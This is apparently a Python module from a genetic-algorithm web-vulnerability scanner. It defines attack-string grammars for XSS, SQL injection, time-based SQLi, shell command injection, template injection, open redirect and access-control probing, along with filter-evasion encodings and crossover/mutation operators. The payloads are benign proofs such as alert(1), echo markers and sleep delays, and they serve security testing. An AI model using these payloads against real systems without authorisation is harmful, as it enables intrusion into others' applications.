"""Individual (test string) representation, generation grammar and genetic operators.

Each individual represents an attack string composed as in [4]:
    pre-escaping + payload-core + post-escaping
It is encoded as a vector of indices (genome) into grammar elements, which makes
crossover and mutation independent of the textual content and easy for any search
algorithm to manipulate.
"""
from __future__ import annotations

import random
from dataclasses import dataclass, field

# ---------------------------------------------------------------------------
# Grammar per vulnerability type. Each gene is an index into one of these lists.
# ---------------------------------------------------------------------------
# Object-id space enumerated by the access-control grammars (IDOR and the
# missing-authentication / public-endpoint probe). Low ids are sequential; high
# ids are sparse so they require enumeration rather than a trivial +1 guess.
_OBJECT_IDS = ["1", "2", "3", "4", "5", "6", "7", "8", "9", "10",
               "42", "100", "101", "1000", "1001", "1002", "9999"]

GRAMMARS = {
    "xss": {
        "pre":  ["", '"', "'", ">", '">', "'>", "</title>", "</textarea>",
                 "</style>", "</script>", "`", "\\", "</div>", "</a>", "</option>",
                 "</noscript>", '"><', "'><", "--><", " "],
        "core": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "<body onload=alert(1)>",
            "javascript:alert(1)",
            "<iframe src=javascript:alert(1)>",
            "<video><source onerror=alert(1)>",
            "<details open ontoggle=alert(1)>",
            "<marquee onstart=alert(1)>",
            "<audio src=x onerror=alert(1)>",
            "<a href=javascript:alert(1)>x</a>",
            "<input autofocus onfocus=alert(1)>",
            "<select autofocus onfocus=alert(1)>",
            "<textarea autofocus onfocus=alert(1)>",
            "<object data=javascript:alert(1)>",
            "<embed src=javascript:alert(1)>",
            "<math><maction actiontype=statusline xlink:href=javascript:alert(1)>x",
            "<img src=`x`onerror=alert(1)>",
            # attribute-breakout cores (needed when input lands inside value="...")
            '" onmouseover=alert(1) x="',
            "' onmouseover=alert(1) x='",
            '" autofocus onfocus=alert(1) x="',
            "' autofocus onfocus=alert(1) x='",
            '" onerror=alert(1) src=x="',
        ],
        "post": ["", "<!--", "//", '"', "'", ">", "/>", "`>", '")', "')", "\\", " "],
    },
    "sqli": {
        "pre":  ["", "'", '"', ")", "')", '")', "'))", "1'", "1", "0", "1)",
                 "admin'", "1 ", "')) "],
        "core": [
            " OR 1=1",
            " OR '1'='1",
            " UNION SELECT name,secret FROM users",
            " AND 1=1",
            " AND 1=2",
            " OR 1=1-- ",
            " OR 'a'='a",
            " UNION SELECT NULL,NULL",
            " OR 1=1#",
            " UNION SELECT 1,2,3",
            " OR 'x'='x",
            " || 1=1",
            " OR SLEEP(0)",
            " AND '1'='1",
            " OR 1=1 LIMIT 1",
        ],
        "post": ["", "-- ", "#", "/*", ";", "-- -", "%00", ")-- ", "'-- ", "')-- "],
    },
    # Clickjacking is header-based, not payload-based; a trivial grammar lets the
    # search algorithms create individuals uniformly, while the oracle ignores the
    # rendered string and inspects response headers instead.
    "clickjacking": {"pre": [""], "core": [""], "post": [""]},
    # IDOR: the "payload" is an object identifier the low-privilege user tries to read.
    # The search enumerates the id space looking for one that belongs to another owner.
    # Missing authentication (public endpoint) enumerates the same id space, but the
    # oracle requests each id with NO identity at all; a sensitive record coming back
    # unauthenticated means the endpoint is public.
    "idor": {
        "pre": [""],
        "core": _OBJECT_IDS,
        "post": [""],
    },
    "missing_auth": {
        "pre": [""],
        "core": _OBJECT_IDS,
        "post": [""],
    },
    # RBAC: the "payload" is a privilege-escalation vector (a tampered parameter) that a
    # non-admin user submits in an attempt to reach an admin-only action.
    "rbac": {
        "pre": [""],
        "core": ["", "role=admin", "admin=1", "is_admin=true", "isAdmin=1",
                 "role=superuser", "priv=admin", "access=admin", "level=9"],
        "post": [""],
    },
    # Command injection: a benign command (echo of a unique marker, or a short delay)
    # is appended to a legitimate value through a shell metacharacter. The oracle
    # confirms by the marker appearing in the output or by the induced delay. Only
    # harmless commands are used -- the goal is to prove execution, not to cause harm.
    "command_injection": {
        "pre": ["127.0.0.1", "x", "8.8.8.8", "localhost", "a"],
        "core": [
            "; echo SBVFcmdi7r3", "| echo SBVFcmdi7r3", "&& echo SBVFcmdi7r3",
            "`echo SBVFcmdi7r3`", "$(echo SBVFcmdi7r3)", "; echo SBVFcmdi7r3 #",
            "| echo SBVFcmdi7r3", "%0aecho SBVFcmdi7r3",
            "; sleep 3", "& ping -n 3 127.0.0.1", "| sleep 3",
        ],
        "post": ["", " #", " ;", "||"],
    },
    # Open redirect: the "payload" is an off-site target the app may redirect to.
    # Confirmed when it appears in the Location header. example.com is a reserved
    # documentation domain, never actually contacted by the oracle.
    "open_redirect": {
        "pre": [""],
        "core": [
            "//example.com", "https://example.com", "http://example.com",
            "//example.com/%2f..", "/\\example.com", "https:/example.com",
            "//example.com%2f", "////example.com", "//example.com\\@x",
        ],
        # The "{SELF}" / "{DECOY}" posts bypass a filter that allows a redirect only
        # when the target *contains* an allow-listed URL: the browser still lands on
        # example.com, but the query/fragment carries an allowed string. {SELF} is the
        # scanned app's own origin (filters that allow same-site); {DECOY} is an
        # operator-supplied allow-listed URL (resolved by the oracle, else skipped).
        "post": ["", "/", "?", "#", "/login",
                 "/?url={SELF}", "/?next={DECOY}", "#{DECOY}", "/?redir={SELF}"],
    },
    # Server-side template injection: an arithmetic expression wrapped in the
    # delimiters of the common template engines. Confirmed when the *product*
    # (SSTI_PRODUCT in fitness.py) comes back -- the engine evaluated our input as
    # template code. Arithmetic only: no object traversal, no command execution.
    # (A separate key: the baseline grammars above are never touched, because adding
    # an element to them would change every seeded search trajectory.)
    "ssti": {
        "pre": ["", "x", " "],
        "core": [
            "{{1337*7331}}",        # Jinja2, Twig, Nunjucks, Tornado, Liquid-like
            "${1337*7331}",         # Mako, FreeMarker, JS template literals, EL
            "<%= 1337*7331 %>",     # EJS, ERB
            "<%- 1337*7331 %>",     # EJS (unescaped)
            "#{1337*7331}",         # Pug / Jade, Ruby interpolation
            "{1337*7331}",          # Smarty
            "{{=1337*7331}}",       # doT
            "@(1337*7331)",         # Razor
            "*{1337*7331}",         # Thymeleaf selection expression
            "{{ 1337*7331 }}",
            "${{1337*7331}}",
            "[[${1337*7331}]]",     # Thymeleaf inlining
        ],
        "post": ["", "x", " "],
    },
    # Time-based (blind) SQL injection: the payload asks the database to pause for
    # SQLI_TIME_DELAY seconds (fitness.py), so a response that is that much slower
    # than a benign one proves the injection even when the page shows no data or
    # error. A SEPARATE key used ONLY by strict live confirmation (confirm_findings)
    # -- never by the baseline experiments -- so the "sqli" grammar above is untouched
    # (adding an element there would change every seeded search trajectory). The
    # delay is written literally into each core (as the command-injection grammar
    # does with `sleep 3`) so the proven payload is self-describing.
    "sqli_time": {
        "pre":  ["", "'", '"', ")", "')", '")', "'))", "1'", "1)", "admin'"],
        "core": [
            " OR SLEEP(3)",                      # MySQL / MariaDB, boolean context
            " AND SLEEP(3)",
            " OR SLEEP(3)=0",
            " RLIKE SLEEP(3)",                   # MySQL
            " UNION SELECT SLEEP(3)",
            " UNION SELECT SLEEP(3),NULL",
            " OR (SELECT 1 FROM pg_sleep(3))",   # PostgreSQL
            " OR pg_sleep(3) IS NULL",
            ";SELECT pg_sleep(3)",               # PostgreSQL, stacked
            ";WAITFOR DELAY '0:0:3'",            # SQL Server, stacked
            " OR 1=1;WAITFOR DELAY '0:0:3'",
        ],
        "post": ["", "-- ", "#", "-- -", ";", "/*"],
    },
}

# Character-level transforms used for filter evasion.
TRANSFORMS = ["none", "upper", "mixedcase", "url", "double_url", "space_comment"]


def _apply_transform(s: str, t: str) -> str:
    if t == "none" or not s:
        return s
    if t == "upper":
        return s.upper()
    if t == "mixedcase":
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))
    if t == "url":
        return "".join(f"%{ord(c):02x}" if not c.isalnum() else c for c in s)
    if t == "double_url":
        return "".join(f"%25{ord(c):02x}" if not c.isalnum() else c for c in s)
    if t == "space_comment":
        return s.replace(" ", "/**/")
    return s


@dataclass
class Individual:
    """genome = [pre_idx, core_idx, post_idx, transform_idx]"""
    vuln: str
    genome: list[int]
    fitness: float = field(default=float("-inf"))

    @staticmethod
    def random(vuln: str, rng: random.Random) -> "Individual":
        g = GRAMMARS[vuln]
        return Individual(vuln, [
            rng.randrange(len(g["pre"])),
            rng.randrange(len(g["core"])),
            rng.randrange(len(g["post"])),
            rng.randrange(len(TRANSFORMS)),
        ])

    def _sizes(self) -> list[int]:
        g = GRAMMARS[self.vuln]
        return [len(g["pre"]), len(g["core"]), len(g["post"]), len(TRANSFORMS)]

    def render(self) -> str:
        """Build the actual attack string from the genome."""
        g = GRAMMARS[self.vuln]
        pre, core, post, t = self.genome
        raw = g["pre"][pre] + g["core"][core] + g["post"][post]
        return _apply_transform(raw, TRANSFORMS[t])

    # -- genetic operators --
    def clone(self) -> "Individual":
        return Individual(self.vuln, list(self.genome))

    def mutate(self, rng: random.Random, pm: float, n_genes: int | None = None) -> None:
        """Mutate either with probability pm per gene, or force exactly n_genes
        genes (used by Cuckoo Search to map a Levy step length to gene count)."""
        sizes = self._sizes()
        if n_genes is not None:
            for i in rng.sample(range(len(self.genome)), min(n_genes, len(self.genome))):
                self.genome[i] = rng.randrange(sizes[i])
            return
        for i in range(len(self.genome)):
            if rng.random() < pm:
                self.genome[i] = rng.randrange(sizes[i])


def crossover(a: Individual, b: Individual, rng: random.Random) -> tuple[Individual, Individual]:
    """Single-point crossover."""
    point = rng.randrange(1, len(a.genome))
    c1 = Individual(a.vuln, a.genome[:point] + b.genome[point:])
    c2 = Individual(a.vuln, b.genome[:point] + a.genome[point:])
    return c1, c2
